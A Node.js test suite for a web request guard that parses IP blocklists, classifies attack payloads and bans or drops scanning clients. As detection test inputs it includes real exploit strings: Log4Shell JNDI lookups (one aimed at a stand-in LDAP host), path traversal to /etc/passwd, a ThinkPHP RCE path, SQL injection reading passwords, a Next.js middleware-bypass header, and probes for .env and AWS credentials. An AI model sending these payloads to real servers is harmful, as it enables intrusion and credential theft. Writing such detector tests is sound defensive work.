// The guard (sensor/guard.mjs): what is decided on the spot, inside the host.
import { test } from "node:test";
import assert from "node:assert/strict";
import { Guard } from "../sensor/guard.mjs";
import { FEEDS, parseFeed, RangeSet, lookupIn } from "../core/lists.mjs";
import { classify, classifyRequest } from "../core/payloads.mjs";
import { netOf } from "../core/net.mjs";

const feed = (id) => FEEDS.find((f) => f.id === id);
function guard(lists = {}) {
  const sent = [];
  const g = new Guard({ emit: (m) => sent.push(m) });
  const m = new Map();
  for (const [id, text] of Object.entries(lists)) m.set(id, parseFeed(feed(id), text));
  g.useLists(m);
  return { g, sent };
}

test("ranges: CIDRs merge, edges hold, IPv6; pack/unpack survives a worker hop", () => {
  const r = new RangeSet();
  for (const e of ["10.0.0.0/8", "11.0.0.0/8", "45.148.10.0/24", "1.2.3.4", "2001:db8::1", "2a01:4f8::/32", "bogus"]) r.add(e);
  r.seal();
  assert.equal(r.start.length, 3);
  const u = RangeSet.unpack(structuredClone(r.pack()));
  for (const ip of ["11.255.255.255", "45.148.10.120", "1.2.3.4", "2001:db8::1", "2a01:4f8:1:2::3"]) assert.ok(u.has(ip), ip);
  for (const ip of ["12.0.0.0", "45.148.11.0", "1.2.3.5", "2001:db8::2"]) assert.equal(u.has(ip), false, ip);
});

test("list formats: IPsum tiers, the elsnet page", () => {
  const ipsum = parseFeed(feed("ipsum"), "45.148.10.120\t4\n57.129.136.57\t1\n");
  assert.ok(ipsum.strong.has("45.148.10.120"));
  assert.ok(ipsum.weak.has("57.129.136.57"));
  const els = parseFeed(feed("elsnet"), "<pre>\n host_bb.x.com 223.223.149.161 2015/08/28-11:12:21 1\n - 10.1.2.3 2021/01/01-00:00:00 1</pre>");
  assert.deepEqual(els.weak.has("223.223.149.161"), { host: "host_bb.x.com", since: "2015-08-28 11:12:21", hits: 1 });
  assert.equal(els.weak.count, 1);
  assert.deepEqual(lookupIn(new Map([["ipsum", ipsum]]), "45.148.10.120").map((l) => l.strength), ["strong"]);
});

test("payload signatures have names", () => {
  assert.equal(classify("/backup/.env").id, "env-file");
  assert.equal(classify("/.git/config").id, "vcs");
  assert.equal(classify("/%2e%2e/%2e%2e/etc/passwd").id, "traversal");
  assert.equal(classify("/?x=${jndi:ldap://a/b}").id, "log4shell");
  assert.equal(classify("/wp-login.php").id, "wordpress");
  assert.equal(classify("/ihfdfhdsif.php").id, "php-probe");
  for (const p of ["/", "/test", "/api/status", "/assets/x.js", "/docs/env.md", "/wp-content/uploads/a.png"]) assert.equal(classify(p).score, 0, p);
});

test("networks for grouping", () => {
  assert.equal(netOf("35.236.186.124"), "35.236.186.0/24");
  assert.equal(netOf("35.236.186.124", true), "35.236.0.0/16");
  assert.equal(netOf("2a00:1450:4001:82a::4"), "2a00:1450:4001::/48");
});

test("strong list: banned on sight, and the app is told", () => {
  const { g, sent } = guard({ ipsum: "45.148.10.120\t4\n57.129.136.57\t1\n" });
  const info = { path: "/", host: "x.example", country: "NL" };
  assert.equal(g.gate("45.148.10.120", info).status, 403);
  assert.equal(info._bw.dec, "ban");
  assert.equal(sent[0].t, "ban");
  assert.match(sent[0].b.reason, /IPsum/);
  assert.equal(g.gate("45.148.10.120", { path: "/" }).status, 403);
  assert.equal(g.gate("57.129.136.57", { path: "/" }), null, "weak alone: through");
});

test("payloads: dropped, banned on the second; probe + mark bans; strict bans the first", () => {
  const { g } = guard({ ipsum: "57.129.136.57\t1\n" });
  assert.equal(g.gate("35.236.186.124", { path: "/svelte/.env" }).status, 404);
  assert.equal(g.gate("35.236.186.124", { path: "/vite/.env" }).status, 403);
  assert.equal(g.gate("165.227.62.8", { path: "/wp-login.php" }), null);
  assert.equal(g.gate("57.129.136.57", { path: "/ihfdfhdsif.php" }).status, 403);
  g.apply({ t: "strict", until: Date.now() + 60000 });
  assert.equal(g.gate("203.0.113.5", { path: "/.git/config" }).status, 403, "during a wave the first payload bans");
});

test("never you: private, signed-in, a session, allow list; a sign-in lifts a ban", () => {
  const { g, sent } = guard({ firehol1: "93.184.0.0/16\n185.199.0.0/16\n8.8.8.0/24\n" });
  assert.equal(g.gate("192.168.1.20", { path: "/.env" }), null);
  g.trust("93.184.216.34");
  assert.equal(g.gate("93.184.216.34", { path: "/.env" }), null);
  assert.equal(g.gate("185.199.108.153", { path: "/", trusted: () => true }), null);
  assert.ok(sent.some((m) => m.t === "trust" && m.ip === "185.199.108.153"), "the app hears of it");
  g.apply({ t: "allow", ip: "8.8.8.8", on: true });
  assert.equal(g.gate("8.8.8.8", { path: "/.env" }), null);
  assert.equal(g.gate("8.8.8.9", { path: "/" }).status, 403);
  g.trust("8.8.8.9");
  assert.equal(g.gate("8.8.8.9", { path: "/" }), null);
});

test("this machine's own address: not trusted, not banned, payloads dropped unless it's your session", () => {
  const { g } = guard({ firehol1: "93.184.0.0/16\n" });
  g.apply({ t: "own", list: ["93.184.216.34"] });
  g.trust("93.184.216.34");
  assert.equal(g.isTrusted("93.184.216.34"), false);
  assert.equal(g.gate("93.184.216.34", { path: "/" }), null);
  assert.equal(g.gate("93.184.216.34", { path: "/.env" }).status, 404);
  assert.equal(g.gate("93.184.216.34", { path: "/.env", trusted: () => true }), null);
});

test("known services (benign verdict): probes and a list mark don't ban; two secret hunts do", () => {
  const { g } = guard({ ipsum: "138.68.86.32\t1\n66.249.66.1\t1\n" });
  g.apply({ t: "verdict", ip: "66.249.66.1", v: { benign: true, bad: false, level: "notice", why: ["Googlebot"] } });
  for (const p of ["/wp-login.php", "/phpmyadmin/", "/x.php", "/cgi-bin/", "/owa/"]) g.gate("66.249.66.1", { path: p });
  assert.equal(g.bans.has("66.249.66.1"), false, "a crawler asking for software that isn't here");
  g.apply({ t: "verdict", ip: "138.68.86.32", v: { benign: true, bad: false, level: "malicious", why: ["LeakIX"] } });
  assert.equal(g.gate("138.68.86.32", { path: "/.env" }).status, 404, "the first: dropped");
  assert.equal(g.gate("138.68.86.32", { path: "/.git/config" }).status, 403, "the second: banned");
  assert.match(g.bans.get("138.68.86.32").reason, /hunted secrets.*LeakIX/);
});

test("new patterns: phishing-kit hunters, edge exploits, cluster APIs, attack tools by User-Agent", () => {
  const { g } = guard();
  // 146.70.134.142's walk on 2026-10-14: a phishing-kit hunter
  assert.equal(g.gate("146.70.134.142", { path: "/js/raif_ch.js" }).status, 404);
  assert.equal(g.gate("146.70.134.142", { path: "/js/twint_ch.js" }).status, 403);
  assert.equal(classify("/static/style/sys_files/index.js").id, "phish-kit");
  assert.equal(classify("/remote/fgt_lang?lang=/../../../..//////////dev/").score, 3);
  assert.equal(classify("/api/v1/namespaces/default/secrets").id, "infra-api");
  assert.equal(classify("/index.php?s=/Index/\\think\\app/invokefunction").id, "thinkphp-rce");
  // a long opaque token is data: a random one spelling "ognl" must not be an attack
  assert.ok(!classify("/860562e15a39/XM2gw0AXCte9GoCAn3JmOGnLq8fHmUSvSetEfVGnceXtDEognlAbC").id);
  assert.equal(classify("/struts/ognl").id, "rce");
  assert.equal(classify("/phpinfo.php").id, "info-leak");
  assert.equal(g.gate("198.51.100.7", { path: "/", ua: "sqlmap/1.8#stable" }).status, 404, "an attack tool's request never reaches the app");
  assert.equal(g.gate("198.51.100.8", { path: "/", ua: "l9explore/1.2.2" }), null, "a mass scanner only marks");
  for (let i = 0; i < 12; i++) g.gate("198.51.100.8", { path: "/", ua: "l9explore/1.2.2" });
  assert.equal(g.bans.has("198.51.100.8"), false, "its name alone never adds up to a ban");
  assert.equal(classifyRequest("/", "curl/7.81.0").score, 0, "curl is just curl");
  for (const p of ["/assets/js/auth.js", "/css/support_parent.css", "/api/query?q=hello", "/search?query=cats", "/docs/info.md", "/js/app_main.js"]) assert.equal(classify(p).score, 0, p);
});

test("state from the app replaces the guard's, and the log line carries everything", () => {
  const { g } = guard();
  g.apply({ t: "state", bans: [["203.0.113.9", { reason: "by hand", until: null, source: "manual" }]], allow: [], trusted: [], own: [], verdicts: [], settings: { auto: true } });
  const info = { path: "/x?y=1", method: "GET", host: "27715.tunnel.example", country: "US", ua: "curl/8", referer: "", port: 27715, trace: "K7M2-9XQ4-TDHW" };
  assert.equal(g.gate("203.0.113.9", info).status, 403);
  const e = g.entry("203.0.113.9", info, { status: 403, bytes: 8, ms: 0 });
  assert.equal(e.dec, "block"); assert.equal(e.why, "by hand"); assert.equal(e.port, 27715); assert.equal(e.st, 403); assert.equal(e.ua, "curl/8"); assert.equal(e.trace, "K7M2-9XQ4-TDHW");
});

test("your devices: their addresses are trusted as of when used; a request with a device key is marked and never banned", () => {
  const { g } = guard({ ipsum: "45.148.10.120\t4\n" });
  const long = Date.now() - 40 * 864e5, recent = Date.now() - 864e5;
  g.apply({ t: "devices", addresses: { "198.51.100.7": { last: recent }, "198.51.100.8": { last: long } } });
  assert.equal(g.isTrusted("198.51.100.7"), true);
  assert.equal(g.isTrusted("198.51.100.8"), false, "used 40 days ago: no longer");
  g.trust("198.51.100.9");
  g.apply({ t: "devices", addresses: { "198.51.100.9": { last: long } } });
  assert.equal(g.isTrusted("198.51.100.9"), true, "an older time never pushes back a newer one");
  // a device key on a strong-listed address (a phone on a dirty mobile network)
  const info = { path: "/.env", host: "x.example", device: "dev-a", trusted: () => true };
  assert.equal(g.gate("45.148.10.120", info), null);
  assert.equal(g.bans.has("45.148.10.120"), false);
  assert.equal(g.entry("45.148.10.120", info, { status: 200 }).dev, "dev-a");
  assert.equal(g.entry("203.0.113.1", { path: "/" }, {}).dev, undefined);
});

test("public tunnels: scanned first (a checking page, the app asked once), cleared ones pass, flagged ones are blocked; yours never wait", () => {
  const { g, sent } = guard();
  const pub = (extra = {}) => ({ path: "/", host: "radio.tunnel.example.com", port: 3000, access: "public", ...extra });
  let r = g.gate("198.51.100.20", pub());
  assert.equal(r.status, 403); assert.equal(r.page, "checking");
  assert.equal(g.gate("198.51.100.20", pub()).page, "checking");
  assert.equal(sent.filter((m) => m.t === "scan" && m.ip === "198.51.100.20").length, 1, "asked once, not per request");
  assert.equal(g.gate("198.51.100.20", { ...pub(), access: "login" }), null, "a login tunnel: its login does the job");
  const v0 = g.edgeVersion;
  g.apply({ t: "cleared", ip: "198.51.100.20", at: Date.now() });
  assert.ok(g.edgeVersion > v0, "the relay in front hears of it");
  assert.equal(g.gate("198.51.100.20", pub()), null, "scanned clean: through");
  g.apply({ t: "cleared", ip: "198.51.100.21", at: Date.now() - 8 * 864e5 });
  assert.equal(g.gate("198.51.100.21", pub()).page, "checking", "a week later: scanned again");
  g.apply({ t: "verdict", ip: "198.51.100.22", v: { bad: true, benign: false, level: "suspicious", why: ["on StopForumSpam"] } });
  r = g.gate("198.51.100.22", pub());
  assert.equal(r.page, "blocked"); assert.match(r.why, /flagged by the scan: on StopForumSpam/);
  g.apply({ t: "verdict", ip: "66.249.66.1", v: { bad: false, benign: true, level: "notice", why: ["Googlebot"] } });
  assert.equal(g.gate("66.249.66.1", pub()), null, "a known service");
  assert.equal(g.gate("198.51.100.23", pub({ trusted: () => true })), null, "signed in, or one of your devices: at once");
  assert.equal(g.gate("198.51.100.24", pub({ device: "d1", trusted: () => true })), null);
  const info = pub(); g.gate("198.51.100.25", info);
  assert.equal(g.entry("198.51.100.25", info, { status: 403 }).dec, "check");
  g.apply({ t: "settings", settings: { scanFirst: false } });
  assert.equal(g.gate("198.51.100.26", pub()), null, "switched off: as before");
  g.apply({ t: "settings", settings: { scanFirst: true } });
  g.apply({ t: "ban", ip: "203.0.113.5", b: { reason: "x", until: null, source: "payload" } });
  assert.equal(g.gate("203.0.113.5", { path: "/" }).page, "blocked");
  const e = g.edge();
  assert.ok(e.on);
  assert.ok(e.cleared.includes("198.51.100.20") && e.cleared.includes("198.51.100.23"), "cleared and trusted");
  assert.ok(!e.cleared.includes("198.51.100.21"));
  assert.deepEqual(e.banned, ["203.0.113.5"]);
});

test("fast: 100k decisions well under a second", () => {
  const lines = [];
  for (let i = 0; i < 50000; i++) lines.push(`${(i >> 16) & 255}.${(i >> 8) & 255}.${i & 255}.${(i * 7) & 255}\t1`);
  const { g } = guard({ ipsum: lines.join("\n"), firehol1: "5.188.10.0/23\n" });
  const t0 = performance.now();
  for (let i = 0; i < 100000; i++) g.gate(`${(i * 13) & 255}.${(i >> 3) & 255}.${i & 255}.${(i * 3) & 255}`, { path: i % 7 ? "/assets/app.js" : "/index.html" });
  const ms = performance.now() - t0;
  assert.ok(ms < 1500, `took ${Math.round(ms)} ms`);
  assert.ok(g.stats.us / g.stats.requests < 15, `${(g.stats.us / g.stats.requests).toFixed(1)} µs a request`);
});

test("a tunnel that doesn't check addresses: listed visitors pass, attacks and scanners don't", () => {
  const { g } = guard();
  g.settings.scanFirst = true;
  const open = (x = {}) => ({ method: "GET", path: "/demo/", host: "site.example", access: "public", ipChecks: false, ua: "Mozilla/5.0 Chrome/144", ...x });
  // the same addresses elsewhere: held or blocked; here: straight in
  assert.equal(g.gate("198.51.100.7", { ...open(), ipChecks: undefined })?.page, "checking");
  assert.equal(g.gate("198.51.100.7", open()), null);
  g.apply({ t: "verdict", ip: "198.51.100.8", v: { bad: true, why: ["flagged"] } });
  assert.equal(g.gate("198.51.100.8", open()), null);
  const old = Date.now() - 2 * 3600e3;
  for (const [ip, source] of [["198.51.100.9", "list"], ["198.51.100.10", "lookup"]]) g.apply({ t: "ban", ip, b: { source, reason: "listed", until: null, at: Date.now() } });
  g.apply({ t: "ban", ip: "198.51.100.11", b: { source: "payload", reason: "an old one", until: null, at: old } });
  for (const ip of ["198.51.100.9", "198.51.100.10", "198.51.100.11"]) {
    assert.equal(g.gate(ip, open()), null, ip);
    assert.equal(g.gate(ip, { ...open(), ipChecks: true })?.status, 403, ip);          // other tunnels still refuse it
  }
  // a ban you set, and one earned within the hour, still hold
  g.apply({ t: "ban", ip: "198.51.100.12", b: { source: "manual", reason: "you", until: null, at: old } });
  g.apply({ t: "ban", ip: "198.51.100.13", b: { source: "payload", reason: "just now", until: null, at: Date.now() } });
  assert.equal(g.gate("198.51.100.12", open())?.status, 403);
  assert.equal(g.gate("198.51.100.13", open())?.status, 403);
  // what a request carries is still judged: payloads, attack tools, scanners
  assert.equal(g.gate("203.0.113.1", open({ path: "/?id=1%20union%20select%20password%20from%20users--" }))?.status, 404);
  assert.equal(g.gate("203.0.113.2", open({ path: "/.env" }))?.status, 404);
  assert.equal(g.gate("203.0.113.3", open({ ua: "sqlmap/1.8" }))?.status, 404);
  assert.equal(g.gate("203.0.113.4", open({ ua: "Mozilla/5.0 zgrab/0.x" }))?.status, 404);
  for (let i = 0; i < 2; i++) g.gate("203.0.113.5", open({ path: "/.env" }));
  assert.equal(g.gate("203.0.113.5", open())?.status, 403, "two payloads: banned, for this tunnel too");
});
test("a name for programs: HTTP libraries pass there, and only there; scanners, attacks and bans don't", () => {
  const { g } = guard();
  g.apply({ t: "settings", settings: { apiHosts: "api.example hooks.example" } });
  const ask = (ua, x = {}) => ({ method: "POST", path: "/mcp", host: "api.example", access: "public", ipChecks: false, ua, ...x });
  const libs = ["Python/3.14 aiohttp/3.14.4", "python-httpx/0.27.2", "python-requests/2.32.3", "Python-urllib/3.12", "Go-http-client/1.1", "okhttp/4.12.0", "Java/1.8.0_292"];
  for (const ua of libs) {
    assert.equal(g.gate("198.51.100.30", ask(ua)), null, ua);
    assert.equal(g.gate("198.51.100.30", ask(ua, { host: "API.example:443" })), null, ua);
    for (const host of ["other.example", "x.api.example", "api.example.evil.example", ""]) assert.equal(g.gate("198.51.100.30", ask(ua, { host }))?.status, 404, `${ua} on ${host}`);
  }
  // a scanner's own name isn't a library's, not even next to one
  for (const [i, ua] of ["Mozilla/5.0 zgrab/0.x", "l9explore/1.2.2 Go-http-client/1.1", "httpx - Open-source project (github.com/projectdiscovery/httpx)", "masscan/1.3 python-requests/2.32", "Scrapy/2.11 aiohttp/3.9", "sqlmap/1.8 python-requests/2.32"].entries())
    assert.equal(g.gate(`203.0.113.${40 + i}`, ask(ua))?.status, 404, ua);
  // what the request carries still counts, and so do bans
  assert.equal(g.gate("198.51.100.32", ask(libs[0], { path: "/.env" }))?.status, 404);
  assert.equal(g.gate("198.51.100.32", ask(libs[0], { path: "/.env" }))?.status, 403, "a second payload bans");
  assert.equal(g.gate("198.51.100.32", ask(libs[0]))?.status, 403);
  g.apply({ t: "ban", ip: "198.51.100.33", b: { source: "manual", reason: "you", until: null, at: 1 } });
  assert.equal(g.gate("198.51.100.33", ask(libs[0]))?.status, 403);
  // taken off the list: turned away again
  g.apply({ t: "settings", settings: { apiHosts: "" } });
  assert.equal(g.gate("198.51.100.34", ask(libs[0]))?.status, 404);
});
test("the relay keeps only the bans a tunnel without address checks keeps too", () => {
  const { g } = guard();
  g.apply({ t: "ban", ip: "198.51.100.1", b: { source: "list", until: null, at: Date.now() } });
  g.apply({ t: "ban", ip: "198.51.100.2", b: { source: "payload", until: null, at: Date.now() } });
  g.apply({ t: "ban", ip: "198.51.100.3", b: { source: "payload", until: null, at: Date.now() - 2 * 3600e3 } });
  g.apply({ t: "ban", ip: "198.51.100.4", b: { source: "manual", until: null, at: 1 } });
  assert.deepEqual(g.edge().banned.length, 4);
  assert.deepEqual(g.edge({ openTunnels: true }).banned.sort(), ["198.51.100.2", "198.51.100.4"]);
});

test("behaviour: a sweep through probes on an app that answers 200 to everything, many kinds of attack, headers", () => {
  const { g } = guard();
  const ip = "198.51.100.77";
  const probes = ["/config.json", "/settings.json", "/composer.json", "/package.json", "/Dockerfile", "/swagger.json", "/aws-exports.js", "/runtime-config.js", "/env.js"];
  let r = null;
  for (const p of probes) { const info = { method: "GET", path: p, ua: "Mozilla/5.0" }; r = g.gate(ip, info) || r; g.after(ip, info, { status: 200 }); }
  assert.ok(r, "the sweep is stopped even though every answer was 200");
  assert.ok(g.scores.get(ip)?.payloads >= 1 || g.bans.has(ip), "and counted against the address");
  // one address, four kinds of attack in a minute
  const { g: g2 } = guard();
  const ip2 = "203.0.113.78";
  let last = null;
  for (const p of ["/wp-login.php", "/cgi-bin/x", "/config.json", "/hystrix.stream"]) { const info = { method: "GET", path: p, ua: "Mozilla/5.0" }; g2.gate(ip2, info); last = info._bw; }
  assert.ok(g2.behav.get(ip2).cats.size >= 4);
  assert.equal(last.sig, "multi-vector", "four kinds of probing in a minute is one scanner");
  // an attack that only shows in a header (Aegis passes them as info.headers)
  const { g: g3 } = guard();
  const d = g3.gate("203.0.113.79", { method: "GET", path: "/", ua: "Mozilla/5.0", headers: { "x-api-version": "${jndi:ldap://203.0.113.9/a}" } });
  assert.equal(d?.status, 404, "a Log4Shell header is dropped");
  const n = g3.gate("203.0.113.80", { method: "GET", path: "/admin", ua: "Mozilla/5.0", headers: { "x-middleware-subrequest": "middleware:middleware:middleware" } });
  assert.equal(n?.status, 404, "the Next.js middleware bypass is dropped");
  assert.equal(g3.gate("203.0.113.81", { method: "GET", path: "/", ua: "Mozilla/5.0", headers: { cookie: "cart={\"items\":[1,2]}; _ga=GA1.2.3.4", "x-forwarded-for": "198.51.100.1, 203.0.113.2" } }), null, "ordinary headers pass");
});

test("a file a parameter names isn't a probe for it; real .env probes still are", () => {
  // a web file browser (AX Files) asking about a file called robo.env
  assert.equal(classifyRequest("/api/ws/8492627/fs/stat?path=%2Fconfig%2Fdata%2Frobo.env").id, null);
  assert.equal(classifyRequest("/files?open=/home/bob/prod.env").id, null);
  assert.equal(classifyRequest("/page?file=/var/www/html/.env").id, "env-file", "a .env dotfile through a parameter is still a hunt");
  for (const p of ["/.env", "/app/.env.production", "/api/.env?x=1", "/x/robo.env"]) assert.equal(classifyRequest(p).id, "env-file", p);
  assert.ok(classifyRequest("/view?file=../../.env").id, "traversal to a .env still counts");
});

test("a shared (home, school, mobile) address: a bad lookup plus one hit stops the request, never bans", () => {
  const { g } = guard();
  g.apply({ t: "settings", settings: { auto: true, drop: true } });
  g.apply({ t: "verdict", ip: "203.0.113.40", v: { bad: true, benign: false, level: "malicious", why: ["dronebl: brute-force attacker"], dc: false } });
  assert.equal(g.gate("203.0.113.40", { path: "/.git/config" }).status, 404, "the payload is dropped");
  assert.equal(g.bans.has("203.0.113.40"), false, "but nobody behind the address is banned");
  assert.equal(g.gate("203.0.113.40", { path: "/" }), null, "and the next normal request goes through");
  assert.equal(g.gate("203.0.113.40", { path: "/.aws/credentials" }).status, 403, "its own second payload bans");
  // the same on a hosting address bans on the first
  g.apply({ t: "verdict", ip: "198.51.100.50", v: { bad: true, benign: false, level: "malicious", why: ["dronebl: brute-force attacker"], dc: true } });
  assert.equal(g.gate("198.51.100.50", { path: "/.git/config" }).status, 403);
});
